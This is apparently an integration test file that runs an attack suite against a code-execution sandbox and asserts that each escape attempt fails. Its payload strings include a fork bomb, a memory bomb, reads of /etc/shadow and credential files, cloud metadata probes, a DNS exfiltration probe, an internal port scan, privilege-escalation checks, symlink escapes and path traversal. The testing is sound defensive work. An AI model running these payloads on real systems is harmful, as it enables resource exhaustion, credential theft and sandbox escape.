"""The attack suite (SPEC 9.3), rows 1-16 and 18-21, through the public API.

Rows 17, 22 and 23 are in test_isolation_between_runs.py. Each test asserts the
expected outcome and then (fixture ``healthy_after``) that a normal run still
succeeds quickly. Run it only against your own local stack.
"""

from __future__ import annotations

import os
import time

import docker
import pytest

from tests.conftest import SafeRunClient, b64

pytestmark = [pytest.mark.integration, pytest.mark.usefixtures("healthy_after")]

OUTPUT_MAX_BYTES = 1024 * 1024
PROXY_CONTAINER = os.environ.get("SAFERUN_PROXY_CONTAINER", "saferun-proxy")


def _proxy_denied(log: str, needle: str) -> bool:
    """True if every proxy log line mentioning ``needle`` is a 403 denial.

    Squid tags a denial ``TCP_DENIED/403``, or ``TCP_DENIED_ABORTED/403`` when the
    client closes the connection right after reading the 403 (seen in practice).
    Both mean the proxy refused the request.
    """
    lines = [line for line in log.splitlines() if needle in line]
    return bool(lines) and all(" TCP_DENIED" in line and "/403 " in line for line in lines)


def _proxy_log_since(client: docker.DockerClient, since: float) -> str:
    logs: bytes = client.containers.get(PROXY_CONTAINER).logs(
        stdout=True, stderr=False, since=int(since) - 2
    )
    return logs.decode(errors="replace")


# ------------------------------------------------------------ resources (1-6)
def test_01_fork_bomb(api: SafeRunClient) -> None:
    code = (
        "import os\nwhile True:\n    try:\n        os.fork()\n    except OSError:\n        pass\n"
    )
    run = api.run(code, timeout_s=5)
    assert run["status"] in ("timed_out", "killed", "failed"), run
    assert run["timings_ms"]["exec"] < 15_000


def test_02_memory_bomb(api: SafeRunClient) -> None:
    run = api.run("x = []\nwhile True:\n    x.append(bytearray(8 * 1024 * 1024))\n", timeout_s=20)
    assert run["status"] == "killed", run
    assert run["error_reason"] in ("oom_killed", "likely_oom")


def test_03_cpu_spin(api: SafeRunClient) -> None:
    run = api.run("while True:\n    pass\n", timeout_s=3)
    assert run["status"] == "timed_out", run
    assert 2_500 <= run["timings_ms"]["exec"] < 9_000


def test_04_sleep_forever(api: SafeRunClient) -> None:
    run = api.run("import time\ntime.sleep(10**6)\n", timeout_s=3)
    assert run["status"] == "timed_out", run


def test_05_output_flood(api: SafeRunClient) -> None:
    run = api.run("while True:\n    print('x' * 1000)\n", timeout_s=20)
    assert (run["status"], run["error_reason"]) == ("killed", "output_limit"), run
    assert run["output_truncated"] is True
    assert len(run["stdout"].encode()) <= OUTPUT_MAX_BYTES


def test_06_disk_fill(api: SafeRunClient) -> None:
    code = (
        "import errno\n"
        "try:\n"
        "    for i in range(500):\n"
        "        with open(f'/workspace/fill_{i}', 'wb') as f:\n"
        "            f.write(b'0' * 1024 * 1024)\n"
        "except OSError as e:\n"
        "    print('ERR', errno.errorcode[e.errno], 'after', i, 'MB')\n"
    )
    run = api.run(code, timeout_s=30, memory_mb=512)
    assert run["status"] == "succeeded", run
    assert "ERR ENOSPC" in run["stdout"]  # capped by the 128 MB tmpfs


# ----------------------------------------------------- filesystem, host (7-10)
def test_07_write_system_files(api: SafeRunClient) -> None:
    code = (
        "for p in ['/usr/local/lib/python3.12/evil.py', '/etc/evil', '/usr/bin/evil', '/evil']:\n"
        "    try:\n"
        "        open(p, 'w').write('x')\n"
        "        print('WROTE', p)\n"
        "    except OSError as e:\n"
        "        print('DENIED', p, e.strerror)\n"
        "root = [l.split()[3].split(',') for l in open('/proc/self/mounts') if l.split()[1] == '/']\n"
        "print('ROOT', 'ro' if root and 'ro' in root[-1] else 'rw')\n"
    )
    run = api.run(code)
    out = run["stdout"]
    assert "WROTE" not in out, out
    assert "ROOT ro" in out, out  # the root filesystem is mounted read-only
    # All four refused: EROFS under runc; gVisor checks ownership first (EACCES).
    denied = [ln for ln in out.splitlines() if ln.startswith("DENIED ")]
    assert len(denied) == 4, out
    assert all(ln.endswith(("Read-only file system", "Permission denied")) for ln in denied), out


def test_08_read_host_secrets(api: SafeRunClient) -> None:
    code = (
        "import os\n"
        "try:\n"
        "    open('/etc/shadow').read()\n"
        "    print('SHADOW READABLE')\n"
        "except OSError as e:\n"
        "    print('shadow', e.strerror)\n"
        "names = {'.env', 'id_rsa', 'id_ed25519', '.pgpass', '.netrc', '.git-credentials',\n"
        "         'credentials.json', 'docker.sock'}\n"
        "found = []\n"
        "for root, dirs, files in os.walk('/'):\n"
        "    if root.startswith(('/proc', '/sys', '/dev')):\n"
        "        dirs[:] = []\n"
        "        continue\n"
        "    found += [os.path.join(root, f) for f in files if f in names]\n"
        "print('FOUND', found)\n"
        "print('ENV', sorted(os.environ))\n"
    )
    run = api.run(code, timeout_s=30)
    out = run["stdout"]
    assert run["status"] == "succeeded", run
    assert "SHADOW READABLE" not in out
    assert "FOUND []" in out
    env_line = next(line for line in out.splitlines() if line.startswith("ENV "))
    for word in ("SAFERUN", "DATABASE", "REDIS", "POSTGRES", "PASSWORD", "SECRET", "TOKEN", "AWS"):
        assert word not in env_line, env_line
    admin = os.environ.get("SAFERUN_ADMIN_TOKEN", "")
    if admin:
        assert admin not in out


def test_09_docker_socket_absent(api: SafeRunClient) -> None:
    code = (
        "import os\n"
        "for p in ('/var/run/docker.sock', '/run/docker.sock', '/run/containerd/containerd.sock'):\n"
        "    print(p, os.path.exists(p))\n"
    )
    run = api.run(code)
    assert "True" not in run["stdout"], run["stdout"]


def test_10_cannot_see_host_processes(api: SafeRunClient) -> None:
    code = (
        "import os\n"
        "procs = []\n"
        "for pid in os.listdir('/proc'):\n"
        "    if pid.isdigit():\n"
        "        try:\n"
        "            raw = open(f'/proc/{pid}/cmdline', 'rb').read()\n"
        "            procs.append(raw.replace(b'\\0', b' ').decode().strip())\n"
        "        except OSError:\n"
        "            pass\n"
        "print(len(procs))\n"
        "print(procs)\n"
    )
    run = api.run(code)
    count, listing = run["stdout"].splitlines()[:2]
    assert int(count) <= 6, listing  # init, sleep, timeout, python (+ the exec itself)
    for name in ("dockerd", "containerd", "uvicorn", "postgres", "redis-server", "saferun"):
        assert name not in listing, listing


# ------------------------------------------------------------- network (11-16)
NONE_NET_PROBE = (
    "import socket, urllib.request\n"
    "try:\n"
    "    socket.create_connection(('1.1.1.1', 80), timeout=3)\n"
    "    print('TCP OK')\n"
    "except OSError as e:\n"
    "    print('TCP FAIL', e.strerror)\n"
    "try:\n"
    "    urllib.request.urlopen('http://example.com', timeout=3)\n"
    "    print('HTTP OK')\n"
    "except Exception as e:\n"
    "    print('HTTP FAIL', type(e).__name__)\n"
    "try:\n"
    "    socket.getaddrinfo('example.com', 80)\n"
    "    print('DNS OK')\n"
    "except OSError:\n"
    "    print('DNS FAIL')\n"
    "print('IFACES', [l.split(':')[0].strip() for l in open('/proc/net/dev').readlines()[2:]])\n"
)


def test_11_no_network_in_none_mode(api: SafeRunClient) -> None:
    run = api.run(NONE_NET_PROBE, timeout_s=15)
    out = run["stdout"]
    assert "TCP FAIL" in out and "HTTP FAIL" in out and "DNS FAIL" in out, out
    assert "IFACES ['lo']" in out


METADATA_PROBE = (
    "import socket, urllib.request, urllib.error\n"
    "try:\n"
    "    socket.create_connection(('169.254.169.254', 80), timeout=3)\n"
    "    print('DIRECT OK')\n"
    "except OSError as e:\n"
    "    print('DIRECT FAIL', e.strerror)\n"
    "try:\n"
    "    r = urllib.request.urlopen('http://169.254.169.254/latest/meta-data/', timeout=10)\n"
    "    print('META OK', r.status)\n"
    "except urllib.error.HTTPError as e:\n"
    "    print('META HTTP', e.code)\n"
    "except Exception as e:\n"
    "    print('META FAIL', type(e).__name__)\n"
)


@pytest.mark.allowlist
@pytest.mark.parametrize("network", ["none", "allowlist"])
def test_12_cloud_metadata_unreachable(
    api: SafeRunClient, docker_client: docker.DockerClient, network: str
) -> None:
    t0 = time.time()
    run = api.run(METADATA_PROBE, timeout_s=20, network=network)
    out = run["stdout"]
    assert run["status"] == "succeeded", run
    assert "DIRECT FAIL" in out and "META OK" not in out, out
    if network == "allowlist":
        assert "META HTTP 403" in out, out  # the proxy refused it
        log = _proxy_log_since(docker_client, t0)
        assert _proxy_denied(log, "169.254.169.254"), log


@pytest.mark.allowlist
def test_13_non_allowlisted_domain_denied(
    api: SafeRunClient, docker_client: docker.DockerClient
) -> None:
    t0 = time.time()
    code = (
        "import urllib.request\n"
        "try:\n"
        "    urllib.request.urlopen('https://example.com/', timeout=10)\n"
        "    print('REACHED')\n"
        "except Exception as e:\n"
        "    print('BLOCKED', e)\n"
    )
    run = api.run(code, timeout_s=20, network="allowlist")
    assert "BLOCKED" in run["stdout"] and "403" in run["stdout"], run
    log = _proxy_log_since(docker_client, t0)
    assert _proxy_denied(log, "example.com:443"), log


@pytest.mark.allowlist
def test_14_allowlisted_pip_install_works(
    api: SafeRunClient, docker_client: docker.DockerClient
) -> None:
    t0 = time.time()
    code = (
        "import importlib, subprocess, sys\n"
        "r = subprocess.run([sys.executable, '-m', 'pip', 'install', '--quiet',\n"
        "                    '--target', '/workspace/.deps', 'six==1.17.0'],\n"
        "                   capture_output=True, text=True)\n"
        "print('pip exit', r.returncode)\n"
        "print(r.stderr[-500:])\n"
        "importlib.invalidate_caches()\n"
        "import six\n"
        "print('six', six.__version__)\n"
    )
    run = api.run(code, timeout_s=60, network="allowlist")
    assert run["status"] == "succeeded", run
    assert "pip exit 0" in run["stdout"] and "six 1.17.0" in run["stdout"], run
    assert run["network"] == "allowlist"
    log = _proxy_log_since(docker_client, t0)
    assert "TCP_TUNNEL/200" in log and "pypi.org:443" in log, log


@pytest.mark.allowlist
def test_15_cannot_bypass_the_proxy(api: SafeRunClient) -> None:
    code = (
        "import socket\n"
        "for host, port in (('1.1.1.1', 443), ('151.101.0.223', 443), ('8.8.8.8', 53)):\n"
        "    try:\n"
        "        socket.create_connection((host, port), timeout=3)\n"
        "        print('DIRECT OK', host)\n"
        "    except OSError as e:\n"
        "        print('direct fail', host, e.strerror)\n"
        "u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n"
        "try:\n"
        "    u.sendto(b'x', ('8.8.8.8', 53))\n"
        "    print('UDP SENT')\n"
        "except OSError as e:\n"
        "    print('udp fail', e.strerror)\n"
        "# DNS exfiltration: the sandbox must not resolve external names at all\n"
        "try:\n"
        "    socket.getaddrinfo('exfil-c2VjcmV0.example.com', 443)\n"
        "    print('DNS RESOLVED')\n"
        "except OSError:\n"
        "    print('dns fail')\n"
    )
    run = api.run(code, timeout_s=30, network="allowlist")
    out = run["stdout"]
    assert run["status"] == "succeeded", run
    assert "DIRECT OK" not in out and "UDP SENT" not in out and "DNS RESOLVED" not in out, out


SERVICE_PROBE = """
import socket
targets = set()
for line in open('/proc/net/route').readlines()[1:]:
    f = line.split()
    dest, gw = (socket.inet_ntoa(bytes.fromhex(x)[::-1]) for x in (f[1], f[2]))
    if gw != '0.0.0.0':
        targets.add(gw)
    if dest != '0.0.0.0':
        parts = dest.split('.')
        parts[3] = '1'
        targets.add('.'.join(parts))
names = {'redis', 'postgres', 'api', 'worker', 'saferun-api-1', 'saferun-redis-1',
         'saferun-postgres-1', 'host.docker.internal', 'gateway.docker.internal'}
open_ports = []
for host in sorted(targets | names):
    for port in (22, 80, 443, 2375, 2376, 5432, 6379, 8000, 9101):
        s = socket.socket()
        s.settimeout(1.5)
        try:
            s.connect((host, port))
            open_ports.append(f'{host}:{port}')
        except OSError:
            pass
        finally:
            s.close()
print('TARGETS', sorted(targets))
print('OPEN', open_ports)
"""


@pytest.mark.allowlist
@pytest.mark.parametrize("network", ["none", "allowlist"])
def test_16_cannot_reach_gateway_or_internal_services(api: SafeRunClient, network: str) -> None:
    """If this ever fails: STOP, document it and mitigate (SPEC 9.3)."""
    run = api.run(SERVICE_PROBE, timeout_s=60, network=network)
    assert run["status"] == "succeeded", run
    assert "OPEN []" in run["stdout"], run["stdout"]


# ------------------------------------------------------- privileges, files (18-21)
def test_18_privilege_escalation(api: SafeRunClient) -> None:
    code = (
        "import os, stat\n"
        "print('ids', os.getuid(), os.geteuid(), os.getgid())\n"
        "try:\n"
        "    os.setuid(0)\n"
        "    print('SETUID OK')\n"
        "except PermissionError:\n"
        "    print('setuid denied')\n"
        "suid = []\n"
        "for root, dirs, files in os.walk('/'):\n"
        "    if root.startswith(('/proc', '/sys', '/dev')):\n"
        "        dirs[:] = []\n"
        "        continue\n"
        "    for f in files:\n"
        "        try:\n"
        "            m = os.lstat(os.path.join(root, f)).st_mode\n"
        "        except OSError:\n"
        "            continue\n"
        "        if stat.S_ISREG(m) and m & (stat.S_ISUID | stat.S_ISGID):\n"
        "            suid.append(os.path.join(root, f))\n"
        "print('SUID', suid)\n"
        "print(''.join(l for l in open('/proc/self/status') if l.startswith(('CapEff', 'NoNewPrivs'))))\n"
    )
    out = api.run(code, timeout_s=30)["stdout"]
    assert "ids 65534 65534 65534" in out
    assert "setuid denied" in out and "SETUID OK" not in out
    assert "SUID []" in out
    assert "CapEff:\t0000000000000000" in out and "NoNewPrivs:\t1" in out, out


def test_19_malicious_output_tar(api: SafeRunClient) -> None:
    code = (
        "import os\n"
        "os.symlink('/etc/passwd', 'out/passwd_link')\n"
        "os.symlink('/', 'out/root_link')\n"
        "os.makedirs('out/sub')\n"
        "os.symlink('../../../../etc', 'out/sub/up')\n"
        "os.mkfifo('out/fifo')\n"
        "open('out/ok.txt', 'w').write('fine')\n"
        "print('done')\n"
    )
    run = api.run(code)
    assert run["status"] == "succeeded", run
    assert [f["path"] for f in run["output_files"]] == ["ok.txt"]
    assert "[saferun] rejected output entry" in run["stderr"]
    assert api.http.get(f"/v1/runs/{run['run_id']}/files/passwd_link").status_code == 404
    ok = api.http.get(f"/v1/runs/{run['run_id']}/files/ok.txt")
    assert ok.status_code == 200 and ok.content == b"fine"


@pytest.mark.parametrize(
    "path", ["../../etc/x", "/etc/x", "a/../../b", "a\\b", "a//b", "", "main.py"]
)
def test_20_path_traversal_in_input(api: SafeRunClient, path: str) -> None:
    r = api.post_run("print(1)", files=[{"path": path, "content_b64": b64(b"x")}])
    assert r.status_code == 400 and r.json()["error"]["code"] == "validation_error", r.text


def test_21_huge_input_rejected(api: SafeRunClient) -> None:
    payload = (
        b'{"code":"print(1)","files":[{"path":"a","content_b64":"'
        + b"A" * (50 * 1024 * 1024)
        + b'"}]}'
    )
    r = api.http.post("/v1/runs", content=payload, headers={"content-type": "application/json"})
    assert r.status_code == 413
